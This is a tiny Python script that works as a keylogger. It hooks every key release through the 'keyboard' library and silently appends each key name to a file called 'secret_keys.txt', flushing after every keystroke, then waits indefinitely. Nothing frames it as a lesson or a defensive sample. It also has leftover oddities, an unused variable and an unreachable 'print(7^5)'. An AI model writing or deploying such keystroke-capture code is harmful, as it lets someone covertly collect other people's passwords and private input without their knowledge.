import keyboard

out_file = open("secret_keys.txt", "w")

def new_key(event):
     out_file.write(event.name)
     button = event.name
     out_file.flush()

keyboard.on_release(callback=new_key)
keyboard.wait()
print(7^5)